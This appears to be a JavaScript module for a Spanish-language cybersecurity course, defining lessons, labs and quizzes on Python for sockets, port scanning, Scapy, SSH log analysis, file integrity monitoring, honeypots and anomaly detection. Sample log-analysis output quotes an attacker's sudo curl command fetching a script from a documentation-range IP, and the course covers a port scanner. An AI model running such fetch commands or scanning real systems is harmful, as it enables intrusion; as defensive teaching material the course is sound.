/* Sección: Python para redes y seguridad (con laboratorios ejecutables en labs/python) */
(function () {
  const { code, box, table, cmds, cards, x, a, ul, ol, diagram } = CA.H;
  const f = (n) => `<a class="btn small" href="labs/python/${n}" target="_blank" rel="noopener">📄 ${n}</a>`;
  const LABS = [
    ['01_log_ssh.py', 'Detectar fuerza bruta y accesos sospechosos en registros de SSH (incluye un registro sintético)', '—'],
    ['02_eco_tcp.py', 'Servidor y cliente TCP en 127.0.0.1: entender sockets', '—'],
    ['03_escaner_puertos.py', 'Escáner de puertos concurrente con asyncio (solo IP privadas/loopback)', '—'],
    ['04_cabeceras_http.py', 'Cabeceras de seguridad HTTP y certificado TLS de tu sitio', 'certifi (opcional)'],
    ['05_scapy_red.py', 'Construir paquetes, ver consultas DNS, vigilar ARP spoofing, resumir un pcap', 'scapy, Npcap en Windows'],
    ['06_integridad_archivos.py', 'Monitor de integridad de archivos con SHA-256 (FIM)', '—'],
    ['07_honeypot.py', 'Honeypot de baja interacción que registra conexiones en JSON Lines', '—'],
    ['08_anomalias_ia.py', 'Detección de inicios de sesión anómalos con Isolation Forest', 'numpy, scikit-learn'],
  ];
  CA.pythonLabsHTML = () => `<h2>🐍 Laboratorios de Python (en tu computadora)</h2>
    <p>Descarga la carpeta <code>labs/python</code> del repositorio (o cada archivo) y ejecútalos con Python 3.10 o superior. Todos están probados.</p>
    ${code('powershell', `cd labs/python
python -m venv .venv
.\\.venv\\Scripts\\Activate.ps1          # Linux/macOS: source .venv/bin/activate
pip install -r requirements.txt       # solo para 05 y 08
python 01_log_ssh.py`, 'Preparar y ejecutar')}
    ${table(['Archivo', 'Qué practicas', 'Dependencias'], LABS.map(([n, d, dep]) => [f(n), d, dep]))}`;

  CA.section({
    id: 'python', icon: '🐍', title: 'Python para redes y seguridad', short: 'Python', group: 'Fundamentos', color: '#3b82f6',
    desc: 'El lenguaje n.º 1 del oficio: sockets, escáner de puertos con asyncio, HTTP y APIs, Scapy, análisis de registros, integridad de archivos, honeypots e IA, con 8 laboratorios ejecutables.',
    lessons: [
      {
        id: 'py-base', lvl: 1, era: 'ahora', t: 'Python esencial pensado para seguridad',
        html: `<p>Python se impuso en seguridad porque es legible, tiene bibliotecas para casi todo (redes, criptografía, datos, IA) y permite pasar de una idea a una herramienta en minutos.</p>
        ${code('powershell', `python --version                 # 3.10 o superior
python -m venv .venv              # entorno aislado por proyecto
.\\.venv\\Scripts\\Activate.ps1      # Linux/macOS: source .venv/bin/activate
pip install requests              # instalar bibliotecas (revisa bien el nombre: typosquatting)`, 'Preparar el entorno')}
        ${code('python', `import re
from collections import Counter
from pathlib import Path

ips_bloqueadas = {"203.0.113.45", "198.51.100.23"}         # set: búsqueda instantánea
eventos = Counter()                                         # contador
patron = re.compile(r"from (\\d+\\.\\d+\\.\\d+\\.\\d+)")         # expresión regular para IPv4

for linea in Path("acceso.log").read_text(encoding="utf-8").splitlines():
    if (m := patron.search(linea)):                         # operador morsa (3.8+)
        ip = m.group(1)
        eventos[ip] += 1

for ip, n in eventos.most_common(5):
    marca = "BLOQUEADA" if ip in ips_bloqueadas else ""
    print(f"{ip:15} {n:5} {marca}")`, 'Estructuras que usarás siempre: set, dict, Counter, regex, f-strings')}
        ${table(['Biblioteca', 'Para qué'], [['<code>socket</code>, <code>asyncio</code>, <code>ipaddress</code>', 'Redes de bajo nivel, concurrencia y direcciones'], ['<code>requests</code> / <code>httpx</code>', 'HTTP y APIs'], ['<code>scapy</code>', 'Crear y analizar paquetes'], ['<code>hashlib</code>, <code>secrets</code>, <code>cryptography</code>', 'Hashes, aleatoriedad segura, cifrado'], ['<code>re</code>, <code>json</code>, <code>csv</code>, <code>pandas</code>', 'Procesar registros y datos'], ['<code>paramiko</code> / <code>netmiko</code>', 'Automatizar SSH y equipos de red'], ['<code>pefile</code>, <code>yara-python</code>', 'Análisis de malware'], ['<code>scikit-learn</code>, <code>pytorch</code>', 'IA y aprendizaje automático']])}
        ${box('tip', 'Buenas prácticas desde el día 1', ul(['Nunca pongas llaves de API en el código: <code>os.environ["VT_API_KEY"]</code>.', 'Usa <code>secrets</code> (no <code>random</code>) para tokens.', 'Maneja excepciones de red (timeouts) y no desactives la verificación TLS.', 'Revisa tu código con <code>bandit -r .</code> y tus dependencias con <code>pip-audit</code>.']))}`,
        q: { p: '¿Qué módulo de Python debe usarse para generar tokens secretos?', o: ['random', 'secrets', 'math', 'time'], a: 1, e: 'secrets usa el generador criptográficamente seguro del sistema operativo; random es predecible.' },
      },
      {
        id: 'py-sockets', lvl: 1, t: 'Sockets: cómo habla un programa por la red',
        html: `<p>Un <b>socket</b> es el extremo de una conexión: IP + puerto + protocolo. Todo programa de red (navegador, servidor web, malware) termina usando sockets.</p>
        ${code('python', `import socket
# Cliente TCP: conectarse, enviar, recibir
with socket.create_connection(("127.0.0.1", 9000), timeout=5) as c:
    c.sendall(b"hola")
    print(c.recv(1024))

# Resolver nombres (DNS) e inspeccionar direcciones
print(socket.getaddrinfo("example.com", 443, proto=socket.IPPROTO_TCP)[0][4])
import ipaddress
print(ipaddress.ip_address("10.0.0.5").is_private)    # True`, 'Lo básico')}
        ${f('02_eco_tcp.py')}
        ${code('bash', `python 02_eco_tcp.py demo           # servidor + cliente en un proceso
python 02_eco_tcp.py servidor       # terminal 1
python 02_eco_tcp.py cliente hola   # terminal 2  → observa la conexión con: ss -tnp | grep 9000`, 'Ejecutar el laboratorio')}
        ${box('cruce', 'Cruce', `<p>Relaciona lo que hace el script con el saludo de tres pasos de ${x('l/r-puertos', 'TCP')}: <code>accept()</code> devuelve la conexión cuando el sistema operativo ya completó SYN, SYN-ACK y ACK.</p>`)}`,
        q: { p: '¿Qué tres elementos identifican el extremo de una conexión de red?', o: ['Nombre, apellido y edad', 'IP, puerto y protocolo', 'MAC, DNS y HTTP', 'CPU, RAM y disco'], a: 1, e: 'Un socket queda definido por la dirección IP, el número de puerto y el protocolo (TCP/UDP).' },
      },
      {
        id: 'py-escaner', lvl: 2, t: 'Escáner de puertos concurrente con asyncio',
        html: `<p>Probar 1 000 puertos uno por uno con un segundo de espera tardaría 16 minutos. Con <b>asyncio</b> se lanzan cientos de intentos a la vez y termina en segundos. Así funcionan herramientas como Nmap, Masscan o RustScan.</p>
        ${code('python', `async def probar(host, puerto, timeout, sem):
    async with sem:                                   # limita la concurrencia
        try:
            r, w = await asyncio.wait_for(asyncio.open_connection(host, puerto), timeout)
        except asyncio.TimeoutError:
            return puerto, "filtrado"                 # nadie respondió: probablemente un firewall
        except (ConnectionRefusedError, OSError):
            return puerto, "cerrado"                  # el SO respondió RST
        w.close()
        return puerto, "abierto"

resultados = await asyncio.gather(*(probar(host, p, 1.0, sem) for p in puertos))`, 'El núcleo del escáner')}
        ${f('03_escaner_puertos.py')}
        ${code('bash', `python 03_escaner_puertos.py 127.0.0.1
python 03_escaner_puertos.py 192.168.56.10 --puertos 1-1024 --concurrencia 200 --banner   # tu VM de laboratorio
python 07_honeypot.py & python 03_escaner_puertos.py 127.0.0.1 --puertos 2222 --banner    # escanea tu propio honeypot`, 'Ejecutar')}
        ${box('warn', 'Límite incorporado', '<p>El script rechaza direcciones públicas a propósito. Escanear sistemas ajenos sin autorización es ilegal; para practicar contra objetivos reales usa plataformas como Hack The Box o TryHackMe, que te dan máquinas autorizadas.</p>')}
        ${box('defensa', 'Vista del defensor', `<p>Mientras escaneas tu VM, captura con Wireshark o revisa <code>journalctl -k</code> si tiene nftables con registro: verás el patrón de ráfagas de SYN que un IDS reconoce. Repite con <code>--concurrencia 5</code>: los escaneos lentos son más difíciles de detectar.</p>`)}`,
        q: { p: 'En un "connect scan", si el sistema responde con RST, el puerto está…', o: ['Abierto', 'Cerrado', 'Filtrado', 'Cifrado'], a: 1, e: 'RST significa que el equipo está ahí pero nada escucha en ese puerto. Sin respuesta suele indicar un firewall.' },
      },
      {
        id: 'py-http', lvl: 2, era: 'ahora', t: 'HTTP, APIs y cabeceras de seguridad',
        html: `${code('python', `import os, requests

r = requests.get("https://api.github.com/repos/python/cpython", timeout=10)
print(r.status_code, r.headers.get("content-type"))
print(r.json()["stargazers_count"])

# APIs de seguridad: la llave SIEMPRE desde variables de entorno
vt = os.environ.get("VT_API_KEY")
if vt:
    h = "44d88612fea8a8f36de82e1278abb02f"      # hash MD5 del archivo de prueba EICAR (inofensivo)
    r = requests.get(f"https://www.virustotal.com/api/v3/files/{h}", headers={"x-apikey": vt}, timeout=20)
    print(r.json()["data"]["attributes"]["last_analysis_stats"])`, 'requests: lo básico y una API de inteligencia de amenazas')}
        ${f('04_cabeceras_http.py')}
        ${code('bash', `python 04_cabeceras_http.py https://tu-sitio.com`, 'Auditar las cabeceras de tu sitio')}
        ${table(['API útil', 'Para qué', 'Plan gratuito'], [['VirusTotal', 'Reputación de archivos, URL, dominios, IP', 'Sí (limitado)'], ['AbuseIPDB', 'Reputación de IP reportadas por abuso', 'Sí'], ['Shodan / Censys', 'Servicios expuestos de una IP', 'Limitado'], ['crt.sh', 'Certificados emitidos', 'Sí, sin llave'], ['NVD / OSV', 'Vulnerabilidades por producto o paquete', 'Sí'], ['Have I Been Pwned', 'Correos en filtraciones', 'De pago (contraseñas por k-anonimato: gratis)']])}
        ${code('python', `import hashlib, requests
def contrasena_filtrada(pw: str) -> int:
    """Consulta Pwned Passwords sin enviar la contraseña: solo los 5 primeros caracteres del hash (k-anonimato)."""
    h = hashlib.sha1(pw.encode()).hexdigest().upper()
    r = requests.get(f"https://api.pwnedpasswords.com/range/{h[:5]}", timeout=10)
    for linea in r.text.splitlines():
        sufijo, veces = linea.split(":")
        if sufijo == h[5:]:
            return int(veces)
    return 0
print(contrasena_filtrada("123456"))   # millones de veces`, '¿Aparece una contraseña en filtraciones? (sin revelarla)')}`,
        q: { p: '¿Cómo consulta Pwned Passwords si tu contraseña está filtrada sin enviarla?', o: ['La cifra con AES', 'Envía solo los primeros 5 caracteres de su hash SHA-1 y compara el resto localmente', 'La envía en base64', 'No es posible'], a: 1, e: 'Es la técnica de k-anonimato: el servidor devuelve cientos de sufijos posibles y la comparación final ocurre en tu equipo.' },
      },
      {
        id: 'py-scapy', lvl: 2, t: 'Scapy: construir y analizar paquetes',
        html: `<p><b>Scapy</b> permite fabricar paquetes capa por capa con el operador <code>/</code>, enviarlos, capturar tráfico y leer archivos pcap. Es la mejor forma de <b>ver</b> el modelo OSI en código.</p>
        ${code('python', `from scapy.all import IP, TCP, ICMP, sr1, rdpcap
p = IP(dst="192.168.56.10") / ICMP()        # ping a TU VM de laboratorio
respuesta = sr1(p, timeout=2, verbose=0)     # requiere administrador/sudo
print(respuesta.summary() if respuesta else "sin respuesta")

for pkt in rdpcap("captura.pcap")[:10]:       # analizar una captura de Wireshark
    print(pkt.summary())`, 'Lo esencial de Scapy')}
        ${f('05_scapy_red.py')}
        ${code('bash', `pip install scapy                    # Windows: instala también Npcap (npcap.com)
python 05_scapy_red.py paquete       # muestra un paquete capa por capa sin enviarlo
sudo python 05_scapy_red.py dns      # tus consultas DNS en vivo
sudo python 05_scapy_red.py arpwatch # defensa: alerta si cambia la MAC de una IP
python 05_scapy_red.py pcap captura.pcap`, 'Modos del laboratorio')}
        ${box('cruce', 'Cruce', `<p>El modo <code>arpwatch</code> detecta el ataque de ARP spoofing explicado en ${x('l/r-ataques', 'Ataques de red')}.</p>`)}`,
        q: { p: 'En Scapy, ¿qué hace el operador "/" entre IP() y TCP()?', o: ['Divide', 'Apila capas: encapsula TCP dentro de IP', 'Compara', 'Cifra'], a: 1, e: 'Cada "/" añade una capa encima de la anterior, exactamente como la encapsulación del modelo de capas.' },
      },
      {
        id: 'py-logs', lvl: 3, t: 'Análisis de registros y detección automatizada',
        html: `<p>Un analista convierte registros en preguntas: ¿quién falló muchas veces? ¿alguno de esos tuvo éxito después? ¿qué hizo luego? El laboratorio implementa justo ese razonamiento sobre un registro sintético de un servidor con un incidente escondido.</p>
        ${f('01_log_ssh.py')} <a class="btn small" href="labs/python/datos/auth_ejemplo.log" target="_blank">📄 datos/auth_ejemplo.log</a>
        ${code('bash', `python 01_log_ssh.py                                  # usa el registro de ejemplo
python 01_log_ssh.py --umbral 20 --json informe.json
sudo python 01_log_ssh.py /var/log/auth.log           # tu servidor real`, 'Ejecutar')}
        ${code('text', `== Fuerza bruta (≥ 10 fallos) ==
  203.0.113.45       79 fallos · usuarios: admin, ana, deploy, luis, oracle, root, test, ubuntu
  198.51.100.23      73 fallos · usuarios: admin, ana, deploy, luis, oracle, root, test, ubuntu
…
== Alertas ==
  CRÍTICO: acceso EXITOSO de 'test' (password) desde 198.51.100.23, que antes falló 73 veces. Posible cuenta comprometida.
  CRÍTICO: 'test' ejecutó con sudo un comando de descarga/ejecución: /usr/bin/curl -s http://198.51.100.23/x.sh`, 'Salida real del laboratorio')}
        ${code('python', `import pandas as pd
df = pd.read_json("informe.json")["accesos_exitosos"].apply(pd.Series)
print(df.groupby(["ip", "usuario"]).size().sort_values(ascending=False))`, 'Siguiente nivel: pandas')}
        ${box('tip', 'Del script al SIEM', '<p>Lo que este script hace con reglas es lo que un SIEM hace a escala con correlación. Exporta tus alertas en JSON (una por línea) y podrás ingerirlas en Wazuh, Elastic o Splunk. Practica también el <a href="#/lab/logs">laboratorio de logs del navegador</a>.</p>')}`,
        q: { p: '¿Cuál es la señal más grave en un registro de SSH?', o: ['Un fallo aislado', 'Muchos fallos seguidos de un acceso exitoso desde la misma IP', 'Un acceso con llave desde la oficina', 'Una conexión cerrada'], a: 1, e: 'Indica que la fuerza bruta probablemente funcionó: hay que tratarla como cuenta comprometida.' },
      },
      {
        id: 'py-defensa', lvl: 3, t: 'Herramientas defensivas: integridad de archivos y honeypot',
        html: `<h3>Monitor de integridad (FIM)</h3>
        <p>Guarda el hash SHA-256 de cada archivo y compara después. Detecta web shells nuevas, binarios reemplazados o configuraciones alteradas.</p>
        ${f('06_integridad_archivos.py')}
        ${code('bash', `python 06_integridad_archivos.py demo
python 06_integridad_archivos.py base /var/www      # foto inicial
python 06_integridad_archivos.py revisar /var/www   # código de salida 1 si hay cambios (útil en cron)`, 'Ejecutar')}
        <h3>Honeypot de baja interacción</h3>
        <p>Un servicio falso que nadie legítimo debería tocar: <b>cualquier</b> conexión es una alerta de alta calidad. El laboratorio imita el saludo de un servidor SSH, registra el primer mensaje y cierra, sin ejecutar nada.</p>
        ${f('07_honeypot.py')}
        ${code('bash', `python 07_honeypot.py                         # 127.0.0.1:2222
ssh -p 2222 prueba@127.0.0.1                  # desde otra terminal
cat honeypot.jsonl                            # eventos en formato JSON Lines`, 'Ejecutar')}
        ${box('tip', 'En el mundo real', '<p>Proyectos como Cowrie (SSH/Telnet de media interacción), T-Pot (plataforma con decenas de honeypots) y los "canary tokens" de Thinkst (archivos, URLs o credenciales trampa que avisan cuando alguien los usa) aplican esta idea. Un honeypot expuesto a internet recibe intentos en minutos: así se mide el "ruido de fondo" de internet.</p>')}`,
        q: { p: '¿Por qué las alertas de un honeypot interno son de tan alta calidad?', o: ['Porque son rápidas', 'Porque ningún usuario legítimo tiene motivo para conectarse a él', 'Porque usan IA', 'Porque bloquean todo'], a: 1, e: 'Al no ofrecer servicio real, cualquier conexión es, como mínimo, reconocimiento.' },
      },
      {
        id: 'py-ia', lvl: 3, era: 'ahora', t: 'IA con Python para seguridad: detección de anomalías',
        html: `<p>El aprendizaje automático no reemplaza las reglas: encuentra lo que nadie escribió como regla. El laboratorio entrena un <b>Isolation Forest</b> con inicios de sesión normales y puntúa eventos raros.</p>
        ${f('08_anomalias_ia.py')}
        ${code('text', `🚨 ALERTA   puntuación 0.799  madrugada+país nuevo+fallos
🚨 ALERTA   puntuación 0.784  descarga masiva nocturna
✅ normal   puntuación 0.626  fuerza bruta lograda          ← ¡el modelo lo deja pasar!
✅ normal   puntuación 0.360  evento normal (control)`, 'Salida real: y una lección importante')}
        ${box('ia', 'La lección', `<p>El tercer caso es gravísimo, pero como solo una característica es rara, el modelo no lo marca. Por eso un SOC combina <b>reglas explícitas</b> (lo que sabemos que es malo) con <b>modelos</b> (lo inesperado) y <b>personas</b> (contexto). Cómo se construyen sistemas de IA más complejos (lectura de labios, reconocimiento de escritura, detección de deepfakes) está en ${x('ia', 'IA aplicada')}.</p>`)}`,
        q: { p: '¿Por qué Isolation Forest es útil cuando no hay ataques etiquetados?', o: ['Porque es supervisado', 'Porque aprende lo normal y aísla lo que se sale de lo común, sin etiquetas', 'Porque usa reglas fijas', 'Porque descifra contraseñas'], a: 1, e: 'Es un método no supervisado: no necesita ejemplos de ataques, algo que casi nunca se tiene en cantidad.' },
      },
    ],
  });
})();
